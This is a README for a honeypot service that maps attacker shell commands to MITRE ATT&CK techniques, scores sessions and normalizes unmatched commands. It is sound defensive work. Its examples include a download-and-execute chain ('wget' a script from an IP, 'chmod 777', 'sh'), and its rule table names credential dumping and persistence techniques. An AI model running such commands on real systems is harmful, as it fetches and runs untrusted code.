# services/attack-rules: `hp-attack-rules`

The workflow's ATT&CK tagging step (Member 2, Day 5). Deployed by
[`infra/live/hub/workflow`](../../infra/live/hub/workflow/README.md).

| File | What |
|---|---|
| `rules.py` | The rules, `analyse(events)`, `normalize(command)`. Pure Python, no AWS |
| `handler.py` | The Lambda: reads a session from `hp-events`, calls `analyse`, counts unmatched commands in `hp-unmatched` |
| `tests/` | Every rule's examples, the ReDoS guard, normalization, and the handler against moto |

## Input and output

The workflow passes the start input (data contract section 4):

```json
{"session_id": "euw1-3f9a1c2b7d4e", "src_ip": "203.0.113.45", "sensor": "euw1"}
```

and gets back:

```json
{
  "techniques": [
    {"id": "T1105", "name": "Ingress Tool Transfer", "tactic": "command-and-control",
     "evidence": "wget http://198.51.100.7/x.sh -O /tmp/x.sh"}
  ],
  "technique_points": 10,
  "commands_total": 6,
  "commands_matched": 5,
  "unmatched_count": 1
}
```

- `techniques` has the data contract's shape (`analysis.techniques`), highest
  severity first, one entry per technique. `evidence` is the first command
  (or event) that matched, cut to 256 characters.
- `technique_points` is the session score's techniques part (below).
- It writes only `hp-unmatched`; the save step writes `analysis`.

## The rules

One rule per technique. Command rules check only the **first 4 KB** of each
command. A command name counts only as a whole word, so `cat uname.txt` isn't
`uname`, while `/usr/bin/wget` is still `wget`.

| Technique | Name | Tactic | Severity | Found in |
|---|---|---|---|---|
| T1082 | System Information Discovery | discovery | low | commands |
| T1033 | System Owner/User Discovery | discovery | low | commands |
| T1057 | Process Discovery | discovery | low | commands |
| T1016 | System Network Configuration Discovery | discovery | low | commands |
| T1049 | System Network Connections Discovery | discovery | low | commands |
| T1083 | File and Directory Discovery | discovery | low | commands |
| T1087.001 | Account Discovery: Local Account | discovery | low | commands |
| T1003.008 | OS Credential Dumping: /etc/passwd and /etc/shadow | credential-access | high | commands |
| T1105 | Ingress Tool Transfer | command-and-control | high | commands; download and upload events |
| T1059.004 | Command and Scripting Interpreter: Unix Shell | execution | high | commands |
| T1059.006 | Command and Scripting Interpreter: Python | execution | high | commands |
| T1098.004 | Account Manipulation: SSH Authorized Keys | persistence | high | commands |
| T1053.003 | Scheduled Task/Job: Cron | persistence | high | commands |
| T1543.002 | Create or Modify System Process: Systemd Service | persistence | high | commands |
| T1136.001 | Create Account: Local Account | persistence | high | commands |
| T1098 | Account Manipulation | persistence | high | commands |
| T1140 | Deobfuscate/Decode Files or Information | defense-evasion | medium | commands |
| T1070.003 | Indicator Removal: Clear Command History | defense-evasion | medium | commands |
| T1222.002 | File and Directory Permissions Modification: Linux and Mac | defense-evasion | medium | commands |
| T1562.001 | Impair Defenses: Disable or Modify Tools | defense-evasion | medium | commands |
| T1070.004 | Indicator Removal: File Deletion | defense-evasion | low | commands |
| T1496 | Resource Hijacking | impact | high | commands |
| T1110.001 | Brute Force: Password Guessing | credential-access | low | 5+ failed logins in the session |
| T1078 | Valid Accounts | initial-access | low | a successful login |

**Severity points** (proposal for data contract section 10): low **2**,
medium **5**, high **10**, summed per session and **capped at 25**, the
techniques budget of the session score. Two high-severity techniques
(say a download and an SSH key) reach 20; a third, or a mix, reaches the cap.
Discovery alone stays small: `uname`, `whoami` and `ls` give 6.
**T1078 (a successful login) is tagged but adds 0 points**: the session score
already gives the login its own 15 (`UNSCORED` in `rules.py`).

**Adding a rule:** add it to `COMMAND_RULES`, add positive and negative
examples to `EXAMPLES` in `tests/test_rules.py` (the tests fail without them),
and run the tests. Use the `_START`/`_END` word guards, and never nest
unbounded repeats such as `(\w+\s)+`: the ReDoS test rejects them. Prefer
bounded repeats (`{0,256}`) after a token that can appear many times (such
as `>`): a second test times each pattern on 1 KB and 4 KB of hostile input
and fails if the time grows more than 8x, which is how quadratic backtracking
shows up.

## Unmatched commands and coverage

Every command no rule matches is normalized (data contract section 5) and
counted in `hp-unmatched`:

| Replaced | By |
|---|---|
| URLs | `<URL>` |
| IPv4 and IPv6 addresses (with an optional `:port`) | `<IP>` |
| Hex runs of 16+ characters, and base64-looking runs of 16+ (digits and mixed case, or `+`/`=`) | `<BLOB>` |
| Paths (`/x`, `./x`, `~/x`) and file names with an extension (`x.sh`) | `<PATH>` |
| Numbers of 4+ digits | `<NUM>` |

`cd /tmp; wget http://198.51.100.7/x.sh; chmod 777 x.sh; sh x.sh` becomes
`cd <PATH>; wget <URL>; chmod 777 <PATH>; sh <PATH>`.

- **`count`** is the number of **sessions** that sent the pattern (a pattern
  repeated in one session counts once); **`ip_count`** is the number of
  distinct source IPs.
- **Coverage** (`pattern_hash = "_coverage"`, `item = "summary"`):
  `matched_commands` and `total_commands` over all analysed sessions.
  Coverage % = matched ÷ total.
- **Retries change nothing:** each count goes up in the same transaction that
  writes a marker item (`session#<id>` or `ip#<ip>`), and only if the marker
  didn't exist yet.
- At most 50 patterns are recorded per session, and at most 5,000 events are
  read, so one hostile session can't cost much.

## Tests

From the repo root, in a virtual environment with `pytest`,
`moto[dynamodb]` and `boto3`:

```sh
python -m pytest services/attack-rules
```

Run each service's tests separately: they all have a `handler` module.
